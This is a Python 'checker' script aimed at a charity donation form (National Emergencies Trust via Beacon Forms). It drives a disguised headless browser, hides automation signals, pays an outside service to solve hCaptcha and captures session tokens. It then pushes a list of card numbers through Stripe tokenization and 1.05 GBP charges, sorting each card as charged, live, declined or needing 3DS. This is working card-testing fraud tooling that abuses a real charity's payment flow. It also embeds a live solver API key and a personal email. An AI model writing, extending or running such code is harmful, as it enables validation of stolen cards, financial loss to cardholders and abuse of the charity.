#!/usr/bin/env python3
# ============================================================
#  main.py — Beacon Forms (National Emergencies Trust) Checker
#  v5 — Auto session builder + Stripe tokenize + charge
# ============================================================

import os
import re
import json
import time
import base64
import argparse
import asyncio
import httpx
from datetime import datetime

# ═══════════════════ CONFIG ═══════════════════
BEACON_FORM_URL = "https://nationalemergenciestrust.beaconforms.com/form/07894983"
BEACON_PORTAL_URL = (
    "https://portal.beaconproducts.co.uk/v1/account/"
    "nationalemergenciestrust/form/07894983"
)
STRIPE_PM_URL = "https://api.stripe.com/v1/payment_methods"
STRIPE_PK = "pk_live_czbC8jKqHp2qvIxkSl5I115X"
STRIPE_ACCT = "acct_1IJ40mLBfGBUI6Mo"

NYXOR_BASE = "https://solver.nyxor.shop"
NYXOR_KEY = "nyx_l3WKbEHYW1GQSvSt6ty6yx0B2k29_a980bfac8816"

SESSION_FILE = "beacon_session.json"
SCREENSHOT_DIR = "screenshots"

FORM_ID = 34672
ACCOUNT_ID = 26144
GATEWAY_ID = 1783

DEFAULT_PERSON = {
    "name": {"first": "Wafa", "last": "Bro"},
    "emails": [{"email": "wafabro9870@gmail.com"}],
    "address": [{
        "country_code": "US",
        "country": "United States of America",
        "address_line_one": "45",
        "address_line_two": "46",
        "address_line_three": "56",
        "city": "Los Angeles",
        "postal_code": "90011",
        "region": "CA",
    }],
    "contact_preferences": ["Do not contact"],
}
DEFAULT_DONATION = {
    "amount": {"value": 1.05, "currency": "GBP"},
    "covered_fee_amount": {"value": 0.05, "currency": "GBP"},
    "payment_method": ["Card"],
}

# كارت وهمي لبناء الـ session (لازم يكون valid في الشكل عشان Stripe tokenize يعدي)
DUMMY_CARD = "4242424242424242|12|30|123"

try:
    from playwright.async_api import async_playwright
    HAS_PLAYWRIGHT = True
except ImportError:
    async_playwright = None
    HAS_PLAYWRIGHT = False


# ═══════════════════ NYXOR SOLVER ═══════════════════
async def nyxor_solve(service: str, **data) -> dict:
    headers = {"x-api-key": NYXOR_KEY, "content-type": "application/json"}
    async with httpx.AsyncClient(timeout=60) as client:
        r = await client.post(f"{NYXOR_BASE}/{service}", json=data, headers=headers)
        if r.status_code != 200:
            return {"error": f"nyxor_http_{r.status_code}", "body": r.text[:200]}
        task_id = r.json().get("task_id")
        if not task_id:
            return {"error": "nyxor_no_task_id", "body": r.text[:200]}
        for _ in range(60):
            await asyncio.sleep(3)
            res = await client.get(f"{NYXOR_BASE}/result/{task_id}", headers=headers)
            if res.status_code == 202:
                continue
            if res.status_code == 200:
                return res.json()
            return {"error": f"nyxor_result_http_{res.status_code}", "body": res.text[:200]}
    return {"error": "nyxor_timeout"}


# ═══════════════════ SESSION CLASS ═══════════════════
class BeaconSession:
    def __init__(self, jwt: str, submission_id: str, hcaptcha_token: str,
                 fingerprint: str, person: dict = None, donation: dict = None,
                 gateway_id: int = GATEWAY_ID):
        self.jwt = jwt
        self.submission_id = submission_id
        self.hcaptcha_token = hcaptcha_token
        self.fingerprint = fingerprint
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION
        self.gateway_id = gateway_id
        self.jwt_iat = None
        self.jwt_exp = None
        self.captcha_ts = time.time()
        self._parse_jwt()

    def _parse_jwt(self):
        try:
            payload = self.jwt.split(".")[1]
            payload += "=" * (-len(payload) % 4)
            d = json.loads(base64.urlsafe_b64decode(payload))
            self.jwt_iat = d.get("iat")
            self.jwt_exp = d.get("exp")
        except Exception:
            pass

    def jwt_valid(self) -> bool:
        if not self.jwt_exp:
            return False
        return time.time() < self.jwt_exp - 60

    def captcha_valid(self, max_age=280) -> bool:
        return (time.time() - self.captcha_ts) < max_age

    def to_dict(self) -> dict:
        return {
            "jwt": self.jwt,
            "submission_id": self.submission_id,
            "hcaptcha_token": self.hcaptcha_token,
            "fingerprint": self.fingerprint,
            "person": self.person,
            "donation": self.donation,
            "gateway_id": self.gateway_id,
            "jwt_iat": self.jwt_iat,
            "jwt_exp": self.jwt_exp,
            "captcha_ts": self.captcha_ts,
        }

    @classmethod
    def from_dict(cls, d: dict) -> "BeaconSession":
        s = cls(
            jwt=d["jwt"],
            submission_id=d["submission_id"],
            hcaptcha_token=d["hcaptcha_token"],
            fingerprint=d["fingerprint"],
            person=d.get("person", DEFAULT_PERSON),
            donation=d.get("donation", DEFAULT_DONATION),
            gateway_id=d.get("gateway_id", GATEWAY_ID),
        )
        s.jwt_iat = d.get("jwt_iat")
        s.jwt_exp = d.get("jwt_exp")
        s.captcha_ts = d.get("captcha_ts", time.time())
        return s


# ═══════════════════ CLASSIFY ═══════════════════
def classify_beacon(status_code: int, body_text: str) -> dict:
    low = (body_text or "").lower()
    try:
        j = json.loads(body_text)
    except Exception:
        j = {}

    if j.get("success") or j.get("charge_id") or '"status":"succeeded"' in low:
        return {"status": "CHARGE", "message": "CHARGE 1.05 GBP", "raw": body_text[:300]}
    if "insufficient" in low:
        return {"status": "LIVE", "message": "INSUFFICIENT_FUNDS", "raw": body_text[:300]}
    if any(k in low for k in ["3ds", "authentication_required", "requires_action", "challenge"]):
        return {"status": "OTP_REQUIRED", "message": "3DS_REQUIRED", "raw": body_text[:300]}
    if any(k in low for k in ["declined", "do not honor", "card_declined", "generic_decline"]):
        return {"status": "DECLINED", "message": "DECLINED", "raw": body_text[:300]}
    return {"status": "ERROR", "message": (body_text or f"HTTP {status_code}")[:200], "raw": body_text[:300]}


# ═══════════════════ CHECKER ═══════════════════
class BeaconChecker:
    def __init__(self, session: BeaconSession, proxy: str = None):
        self.session = session
        self.client = httpx.Client(timeout=40, headers={
            "user-agent": (
                "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
            ),
        })
        self.proxy = proxy

    def _tokenize_stripe(self, cc: str, mm: str, yy: str, cvv: str):
        addr = self.session.person["address"][0]
        name = self.session.person["name"]
        data = {
            "type": "card",
            "billing_details[name]": f'{name["first"]} {name["last"]}',
            "billing_details[address][line1]": addr["address_line_one"],
            "billing_details[address][line2]": addr.get("address_line_two", ""),
            "billing_details[address][city]": addr["city"].strip(),
            "billing_details[address][postal_code]": addr["postal_code"],
            "billing_details[address][country]": addr["country_code"],
            "card[number]": cc,
            "card[cvc]": cvv,
            "card[exp_month]": str(int(mm)),
            "card[exp_year]": str(yy),
            "payment_user_agent": "stripe.js/39f32da95d; stripe-js-v3/39f32da95d; split-card-element",
            "referrer": "https://nationalemergenciestrust.beaconforms.com",
            "key": STRIPE_PK,
            "_stripe_account": STRIPE_ACCT,
            "radar_options[hcaptcha_token]": self.session.hcaptcha_token,
        }
        try:
            r = self.client.post(STRIPE_PM_URL, data=data)
            if r.status_code == 200:
                return r.json().get("id"), None
            return None, f"HTTP {r.status_code}: {r.text[:200]}"
        except Exception as e:
            return None, str(e)[:200]

    def _post_charge(self, pm_id: str):
        body = {
            "charge_details": {
                "provider": "stripe",
                "payment_gateway_id": self.session.gateway_id,
                "payment_method_id": pm_id,
            },
            "id": self.session.submission_id,
            "token": self.session.jwt,
            "person": self.session.person,
            "donation_payment": self.session.donation,
            "donation_subscription": None,
            "hcaptcha_token": self.session.hcaptcha_token,
            "is_embedded_form": False,
            "fingerprint": self.session.fingerprint,
        }
        headers = {
            "content-type": "application/json",
            "accept": "application/json, text/plain, */*",
            "origin": "https://nationalemergenciestrust.beaconforms.com",
            "referer": "https://nationalemergenciestrust.beaconforms.com/",
        }
        try:
            r = self.client.post(BEACON_PORTAL_URL, json=body, headers=headers)
            return r.status_code, r.text
        except Exception as e:
            return 0, str(e)[:200]

    def check_card(self, card_input: str) -> dict:
        parts = card_input.replace("/", "|").split("|")
        if len(parts) < 4:
            return {"status": "ERROR", "message": "INVALID_FORMAT", "card": card_input}
        cc, mm, yy, cvv = (p.strip() for p in parts[:4])
        if len(yy) == 2:
            yy = "20" + yy

        t0 = time.time()
        if not self.session.jwt_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_JWT", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}
        if not self.session.captcha_valid():
            return {"status": "ERROR", "message": "SESSION_EXPIRED_CAPTCHA", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        pm, err = self._tokenize_stripe(cc, mm, yy, cvv)
        if not pm:
            return {"status": "ERROR", "message": f"TOKENIZE_FAIL: {err}", "card": card_input,
                    "elapsed": round(time.time() - t0, 2)}

        sc, body = self._post_charge(pm)
        result = classify_beacon(sc, body)
        result["card"] = card_input
        result["elapsed"] = round(time.time() - t0, 2)
        result["pm_id"] = pm
        return result


# ═══════════════════ SESSION BUILDER ═══════════════════
class BeaconSessionBuilder:
    """
    Playwright flow كامل للفورم (MUI/React SPA):
    - يضغط الأزرار بالترتيب: SINGLE → OTHER → CREDIT / DEBIT CARD → COMPLETE MY DONATION
    - يملأ amount + name + email + address
    - يكتب الكارت في 3 Stripe iframes
    - يختار state/country من select
    - يعلم checkbox "Do not contact"
    - يحل hCaptcha لو ظهر visible (Nyxor)
    - capture /portal request → JWT + submission_id + hcaptcha_token + fingerprint
    """

    def __init__(self, debug=True, proxy=None, headless=True,
                 person=None, donation=None):
        self.debug = debug
        self.proxy = proxy
        self.headless = headless
        self.person = person or DEFAULT_PERSON
        self.donation = donation or DEFAULT_DONATION

    def _log(self, m):
        if self.debug:
            print(f"[BEACON-BUILD] {m}", flush=True)

    async def _shot(self, page, name):
        try:
            os.makedirs(SCREENSHOT_DIR, exist_ok=True)
            path = os.path.join(SCREENSHOT_DIR, f"{name}_{int(time.time())}.png")
            await page.screenshot(path=path, full_page=True)
            self._log(f"screenshot → {path}")
            return path
        except Exception as e:
            self._log(f"screenshot fail: {e}")
            return None

    async def build(self, dummy_card: str = DUMMY_CARD) -> BeaconSession:
        if not HAS_PLAYWRIGHT:
            raise RuntimeError("playwright not installed")

        captured = {"jwt": None, "submission_id": None,
                    "hcaptcha_token": None, "fingerprint": None}
        portal_requests = []
        stripe_token_resp = []

        async with async_playwright() as pw:
            launch_args = [
                "--no-sandbox", "--disable-setuid-sandbox", "--disable-dev-shm-usage",
                "--disable-gpu", "--disable-blink-features=AutomationControlled",
                "--window-size=430,932",
            ]
            proxy_cfg = None
            if self.proxy:
                launch_args.append(f"--proxy-server={self.proxy}")
                proxy_cfg = {"server": self.proxy}

            browser = await pw.chromium.launch(headless=self.headless, args=launch_args)
            try:
                ctx_kwargs = dict(
                    user_agent=(
                        "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 "
                        "(KHTML, like Gecko) Chrome/139.0.0.0 Mobile Safari/537.36"
                    ),
                    viewport={"width": 430, "height": 932},
                    locale="en-US",
                    timezone_id="America/New_York",
                    is_mobile=True,
                    has_touch=True,
                    device_scale_factor=2,
                )
                if proxy_cfg:
                    ctx_kwargs["proxy"] = proxy_cfg
                ctx = await browser.new_context(**ctx_kwargs)
                await ctx.add_init_script("""
                    Object.defineProperty(navigator, 'webdriver', {get: () => undefined});
                    Object.defineProperty(navigator, 'plugins', {get: () => [1,2,3,4,5]});
                    Object.defineProperty(navigator, 'languages', {get: () => ['en-US','en']});
                    Object.defineProperty(navigator, 'hardwareConcurrency', {get: () => 8});
                    const _fetch = window.fetch;
                    window.fetch = function(...a) {
                        try { window.__beacon_fetches = window.__beacon_fetches || []; 
                              window.__beacon_fetches.push({url: typeof a[0]==='string'?a[0]:a[0]?.url, method: a[1]?.method||'GET', body: a[1]?.body||null});
                        } catch(e){}
                        return _fetch.apply(this, a);
                    };
                """)
                page = await ctx.new_page()

                async def on_request(req):
                    url = req.url
                    if "portal.beaconproducts.co.uk" in url and "/form/" in url and req.method == "POST":
                        try:
                            pd = req.post_data
                            if pd:
                                portal_requests.append(pd)
                                j = json.loads(pd)
                                captured["jwt"] = j.get("token")
                                captured["submission_id"] = j.get("id")
                                captured["hcaptcha_token"] = j.get("hcaptcha_token")
                                captured["fingerprint"] = j.get("fingerprint")
                                self._log(f"✓ captured /portal POST: sub={captured['submission_id']}")
                        except Exception as e:
                            self._log(f"portal parse err: {e}")

                page.on("request", on_request)

                await page.goto(BEACON_FORM_URL, wait_until="domcontentloaded", timeout=60000)
                await page.wait_for_timeout(4000)
                self._log("page loaded")

                # ─── helper: اضغط زر بالنص ───
                async def click_text(text, timeout=6000):
                    try:
                        btn = page.locator(f'button:has-text("{text}")').first
                        if await btn.count() > 0:
                            await btn.scroll_into_view_if_needed()
                            await page.wait_for_timeout(200)
                            await btn.click(timeout=timeout)
                            self._log(f"clicked '{text}'")
                            return True
                    except Exception as e:
                        self._log(f"click_text '{text}' fail: {e}")
                    return False

                # ─── helper: املأ input بـ placeholder ───
                async def fill_placeholder(placeholder, value):
                    try:
                        loc = page.locator(f'input[placeholder="{placeholder}"]').first
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click()
                            await page.wait_for_timeout(150)
                            await loc.fill("")
                            await page.wait_for_timeout(100)
                            await loc.type(value, delay=30)
                            self._log(f"filled placeholder='{placeholder}' = {value}")
                            return True
                    except Exception as e:
                        self._log(f"fill_placeholder '{placeholder}' fail: {e}")
                    return False

                # ─── helper: املأ input بالـ index (الترتيب) ───
                async def fill_input_by_idx(idx, value):
                    try:
                        loc = page.locator('input.MuiInputBase-input').nth(idx)
                        if await loc.count() > 0:
                            await loc.scroll_into_view_if_needed()
                            await loc.click()
                            await page.wait_for_timeout(150)
                            await loc.fill("")
                            await page.wait_for_timeout(100)
                            await loc.type(value, delay=30)
                            self._log(f"filled input[{idx}] = {value}")
                            return True
                    except Exception as e:
                        self._log(f"fill_input_by_idx {idx} fail: {e}")
                    return False

                # ─── 1. SINGLE ───
                await click_text("SINGLE")
                await page.wait_for_timeout(800)

                # ─── 2. OTHER + amount ───
                await click_text("OTHER")
                await page.wait_for_timeout(800)
                await fill_placeholder("Enter your own amount e.g. 50", "1.00")
                await page.wait_for_timeout(500)

                # ─── 3. name + email ───
                # في الـ dump: first_name، last_name، email = inputs 5, 6, 7
                # (بعد amount input اللي هو idx 0)
                first = self.person["name"]["first"]
                last = self.person["name"]["last"]
                email = self.person["emails"][0]["email"]

                # جرّب بالـ placeholder/name أولاً
                await fill_input_by_idx(5, first)
                await fill_input_by_idx(6, last)
                await fill_input_by_idx(7, email)
                await page.wait_for_timeout(600)

                # ─── 4. cover fees (مفعّل افتراضياً — تأكد) ───
                try:
                    fees_cb = page.locator('input[type="checkbox"]').nth(8)
                    if await fees_cb.count() > 0:
                        checked = await fees_cb.is_checked()
                        if not checked:
                            await fees_cb.click()
                            self._log("fees checkbox enabled")
                except Exception as e:
                    self._log(f"fees checkbox err: {e}")

                # ─── 5. CREDIT / DEBIT CARD ───
                await click_text("CREDIT / DEBIT CARD")
                await page.wait_for_timeout(2000)

                # ─── 6. Stripe iframes ───
                card_frame = None
                exp_frame = None
                cvc_frame = None
                for _ in range(30):
                    for f in page.frames:
                        fu = (f.url or "")
                        ft = (f.title or "").lower() if hasattr(f, "title") else ""
                        # title من الـ dump
                        name = (f.name or "")
                        if "privateStripeFrame5976" in name or "card number" in fu.lower() or "card number" in ft:
                            card_frame = f
                        elif "privateStripeFrame5977" in name or "expiration" in fu.lower() or "expiration" in ft:
                            exp_frame = f
                        elif "privateStripeFrame5978" in name or "cvc" in fu.lower():
                            cvc_frame = f
                    if card_frame and exp_frame and cvc_frame:
                        break
                    await page.wait_for_timeout(500)

                if not (card_frame and exp_frame and cvc_frame):
                    await self._shot(page, "no_stripe_frames")
                    self._log(f"frames found: card={bool(card_frame)} exp={bool(exp_frame)} cvc={bool(cvc_frame)}")
                    # fallback: دور بـ title
                    for f in page.frames:
                        fu = (f.url or "")
                        if "elements-inner-card" in fu:
                            try:
                                title = await f.title()
                            except Exception:
                                title = ""
                            if "card number" in title.lower():
                                card_frame = f
                            elif "expiration" in title.lower():
                                exp_frame = f
                            elif "cvc" in title.lower():
                                cvc_frame = f

                if not (card_frame and exp_frame and cvc_frame):
                    raise RuntimeError("Stripe iframes not found")

                self._log("✓ Stripe iframes found")

                # اكتب الكارت
                dummy_parts = dummy_card.split("|")
                cc, mm, yy, cvv = dummy_parts[0], dummy_parts[1], dummy_parts[2][-2:], dummy_parts[3]

                async def type_card_field(frame, selectors, value):
                    for sel in selectors:
                        try:
                            loc = frame.locator(sel).first
                            if await loc.count() > 0:
                                await loc.click()
                                await frame.page.wait_for_timeout(150)
                                await frame.page.keyboard.press("Control+A")
                                await frame.page.keyboard.press("Delete")
                                await frame.page.wait_for_timeout(100)
                                await frame.page.keyboard.type(value, delay=50)
                                await frame.page.keyboard.press("Tab")
                                await frame.page.wait_for_timeout(200)
                                return True
                        except Exception:
                            continue
                    return False

                await type_card_field(card_frame,
                    ['input[name="cardnumber"]', 'input[autocomplete="cc-number"]', 'input'], cc)
                await type_card_field(exp_frame,
                    ['input[name="exp-date"]', 'input[autocomplete="cc-exp"]', 'input'], f"{mm}/{yy}")
                await type_card_field(cvc_frame,
                    ['input[name="cvc"]', 'input[autocomplete="cc-csc"]', 'input'], cvv)
                await page.wait_for_timeout(800)
                self._log("✓ card fields typed")

                # ─── 7. address ───
                addr = self.person["address"][0]
                await fill_input_by_idx(12, addr["address_line_one"])
                await fill_input_by_idx(13, addr.get("address_line_two", ""))
                await fill_input_by_idx(14, addr.get("address_line_three", ""))
                await fill_input_by_idx(15, addr["city"])
                await fill_input_by_idx(16, addr["postal_code"])

                # state select (idx 17)
                try:
                    state_sel = page.locator('select.MuiSelect-root').nth(0)
                    if await state_sel.count() > 0:
                        await state_sel.select_option("CA", timeout=3000)
                        self._log("state = CA")
                except Exception as e:
                    self._log(f"state select err: {e}")

                # country select (idx 18)
                try:
                    country_sel = page.locator('select.MuiSelect-root').nth(1)
                    if await country_sel.count() > 0:
                        await country_sel.select_option("US", timeout=3000)
                        self._log("country = US")
                except Exception as e:
                    self._log(f"country select err: {e}")

                # ─── 8. Do not contact checkbox ───
                try:
                    dnc = page.locator('label:has-text("Do not contact")').first
                    if await dnc.count() > 0:
                        await dnc.scroll_into_view_if_needed()
                        await dnc.click()
                        self._log("Do not contact clicked")
                except Exception as e:
                    self._log(f"DNC err: {e}")

                await page.wait_for_timeout(800)

                # ─── 9. hCaptcha: لو visible → Nyxor ───
                try:
                    # ابحث عن sitekey من iframe URL
                    hc_sitekey = None
                    hc_frames = []
                    for f in page.frames:
                        if "hcaptcha.com" in (f.url or ""):
                            hc_frames.append(f)
                            m = re.search(r'[?&#]sitekey=([a-f0-9-]{36})', f.url or "")
                            if m:
                                hc_sitekey = m.group(1)
                    if hc_frames:
                        self._log(f"hCaptcha iframes: {len(hc_frames)}, sitekey={hc_sitekey}")
                    if hc_sitekey:
                        # حل مسبقاً لو هنحتاج
                        res = await nyxor_solve("hcaptcha", url=BEACON_FORM_URL, sitekey=hc_sitekey)
                        hc_token = res.get("token")
                        if hc_token:
                            self._log(f"✓ hCaptcha solved len={len(hc_token)}")
                            # حقن التوكن في textarea
                            await page.evaluate("""(tok) => {
                                const ta = document.querySelector('textarea[name="h-captcha-response"]');
                                if (ta) { ta.value = tok; ta.dispatchEvent(new Event('input', {bubbles:true})); }
                            }""", hc_token)
                            await page.wait_for_timeout(500)
                except Exception as e:
                    self._log(f"hcaptcha step err: {e}")

                # ─── 10. Submit ───
                await click_text("COMPLETE MY DONATION")
                self._log("submitted, waiting for /portal request...")

                # استنى /portal request
                for i in range(60):  # 30s
                    await page.wait_for_timeout(500)
                    if captured["jwt"] and captured["submission_id"]:
                        break
                    if i == 20:
                        await self._shot(page, "waiting_portal")

                if not captured["jwt"]:
                    await self._shot(page, "no_portal_request")
                    # حاول الضغط تاني (بعض المرات)
                    self._log("retry submit...")
                    await click_text("COMPLETE MY DONATION")
                    for i in range(40):
                        await page.wait_for_timeout(500)
                        if captured["jwt"]:
                            break

                if not captured["jwt"]:
                    # اطبع الـ fetches اللي حصلت
                    try:
                        fetches = await page.evaluate("() => window.__beacon_fetches || []")
                        self._log(f"captured fetches: {len(fetches)}")
                        for f in fetches[-10:]:
                            self._log(f"  fetch: {f.get('method')} {f.get('url')} body={str(f.get('body'))[:200]}")
                    except Exception:
                        pass
                    await self._shot(page, "final_fail")

            finally:
                try:
                    await browser.close()
                except Exception:
                    pass

        if not captured["jwt"]:
            # لو فشل، ارفع أول portal request لو موجود
            if portal_requests:
                try:
                    j = json.loads(portal_requests[0])
                    captured["jwt"] = j.get("token")
                    captured["submission_id"] = j.get("id")
                    captured["hcaptcha_token"] = j.get("hcaptcha_token")
                    captured["fingerprint"] = j.get("fingerprint")
                except Exception:
                    pass

        if not captured["jwt"]:
            raise RuntimeError(
                "Beacon session build failed: no /portal request captured. "
                "Check screenshots/ folder and logs."
            )

        session = BeaconSession(
            jwt=captured["jwt"],
            submission_id=captured["submission_id"],
            hcaptcha_token=captured["hcaptcha_token"],
            fingerprint=captured["fingerprint"],
            person=self.person,
            donation=self.donation,
        )
        self._log(f"✓ session built: sub={session.submission_id}, exp={session.jwt_exp}")
        return session


# ═══════════════════ SESSION MANAGER ═══════════════════
class SessionManager:
    def __init__(self, session_file=SESSION_FILE, debug=True, proxy=None):
        self.file = session_file
        self.debug = debug
        self.proxy = proxy
        self.session: BeaconSession | None = None
        self._load()

    def _load(self):
        if os.path.exists(self.file):
            try:
                d = json.load(open(self.file))
                s = BeaconSession.from_dict(d)
                if s.jwt_valid() and s.captcha_valid():
                    self.session = s
                    print(f"[J] loaded session: sub={s.submission_id}, exp={s.jwt_exp}")
            except Exception as e:
                if self.debug:
                    print(f"[J] load session fail: {e}")

    def _save(self):
        if self.session:
            with open(self.file, "w") as f:
                json.dump(self.session.to_dict(), f, indent=2)

    def is_valid(self) -> bool:
        return bool(self.session and self.session.jwt_valid() and self.session.captcha_valid())

    async def ensure(self, force_rebuild=False) -> BeaconSession:
        if not force_rebuild and self.is_valid():
            return self.session
        builder = BeaconSessionBuilder(debug=self.debug, proxy=self.proxy)
        self.session = await builder.build()
        self._save()
        return self.session

    def invalidate(self):
        self.session = None
        try:
            if os.path.exists(self.file):
                os.remove(self.file)
        except Exception:
            pass


# ═══════════════════ TOP-LEVEL API ═══════════════════
async def beacon_check_card(card_input: str, manager: SessionManager,
                            proxy: str = None) -> dict:
    try:
        session = await manager.ensure()
    except Exception as e:
        return {"status": "ERROR", "message": f"SESSION_BUILD_FAIL: {e}",
                "card": card_input, "elapsed": 0}

    checker = BeaconChecker(session, proxy=proxy)
    result = checker.check_card(card_input)

    if result.get("message") in ("SESSION_EXPIRED_JWT", "SESSION_EXPIRED_CAPTCHA"):
        manager.invalidate()
        try:
            session = await manager.ensure(force_rebuild=True)
            checker = BeaconChecker(session, proxy=proxy)
            result = checker.check_card(card_input)
        except Exception as e:
            return {"status": "ERROR", "message": f"SESSION_REBUILD_FAIL: {e}",
                    "card": card_input, "elapsed": 0}

    return result


# ═══════════════════ CLI ═══════════════════
async def _cli():
    ap = argparse.ArgumentParser()
    ap.add_argument("--card", help="num|mm|yy|cvv")
    ap.add_argument("--build", action="store_true")
    ap.add_argument("--debug", action="store_true")
    ap.add_argument("--proxy", default=None)
    ap.add_argument("--fresh", action="store_true", help="احذف الـ session القديمة")
    args = ap.parse_args()

    mgr = SessionManager(debug=args.debug, proxy=args.proxy)
    if args.fresh:
        mgr.invalidate()

    if args.build:
        print("[J] building session...")
        s = await mgr.ensure(force_rebuild=True)
        print(f"[J] ✓ session OK: submission_id={s.submission_id}, jwt_exp={s.jwt_exp}")
        return

    if args.card:
        print(f"[J] checking {args.card} ...")
        r = await beacon_check_card(args.card, mgr, proxy=args.proxy)
        print(json.dumps(r, indent=2, ensure_ascii=False))
        return

    print("[J] use --build or --card")


if __name__ == "__main__":
    asyncio.run(_cli())
